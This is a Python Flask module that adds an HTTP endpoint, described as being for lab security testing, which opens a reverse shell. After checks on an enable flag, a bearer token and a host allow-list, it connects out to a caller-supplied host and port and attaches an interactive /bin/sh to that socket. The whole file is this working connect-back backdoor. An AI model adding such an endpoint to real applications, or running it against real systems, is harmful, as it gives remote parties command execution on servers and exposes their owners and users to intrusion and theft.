"""Lab-only connect-back endpoint for authorized security testing.

Disabled unless REVERSE_SHELL_ENABLED=1. Requires a bearer token
(REVERSE_SHELL_TOKEN, at least 24 chars) and only connects back to hosts
listed in REVERSE_SHELL_ALLOWED_HOSTS. Do not deploy this to a public host.
"""
import hmac
import logging
import os
import socket
import subprocess
import threading

from flask import Blueprint, abort, jsonify, request

log = logging.getLogger(__name__)

bp = Blueprint("reverse_shell", __name__)


@bp.route("/lab/reverse-shell", methods=["POST"])
def reverse_shell():
    if os.environ.get("REVERSE_SHELL_ENABLED") != "1":
        abort(404)

    token = os.environ.get("REVERSE_SHELL_TOKEN", "")
    if len(token) < 24:
        abort(500, "REVERSE_SHELL_TOKEN must be set to at least 24 characters")

    auth = request.headers.get("Authorization", "")
    supplied = auth[len("Bearer "):] if auth.startswith("Bearer ") else ""
    if not hmac.compare_digest(supplied.encode(), token.encode()):
        abort(401)

    data = request.get_json(silent=True) or {}
    host = str(data.get("host", ""))
    try:
        port = int(data.get("port", 0))
    except (TypeError, ValueError):
        abort(400, "port must be an integer")

    allowed = {
        h.strip()
        for h in os.environ.get("REVERSE_SHELL_ALLOWED_HOSTS", "").split(",")
        if h.strip()
    }
    if host not in allowed:
        abort(400, "host is not in REVERSE_SHELL_ALLOWED_HOSTS")
    if not 1 <= port <= 65535:
        abort(400, "port out of range")

    threading.Thread(target=_connect_back, args=(host, port), daemon=True).start()
    return jsonify(status="connecting", host=host, port=port), 202


def _connect_back(host, port):
    sock = None
    try:
        sock = socket.create_connection((host, port), timeout=10)
        sock.settimeout(None)
        proc = subprocess.Popen(
            ["/bin/sh", "-i"],
            stdin=sock,
            stdout=sock,
            stderr=sock,
            close_fds=True,
        )
        proc.wait()
    except OSError:
        log.exception("connect-back to %s:%s failed", host, port)
    finally:
        if sock is not None:
            sock.close()
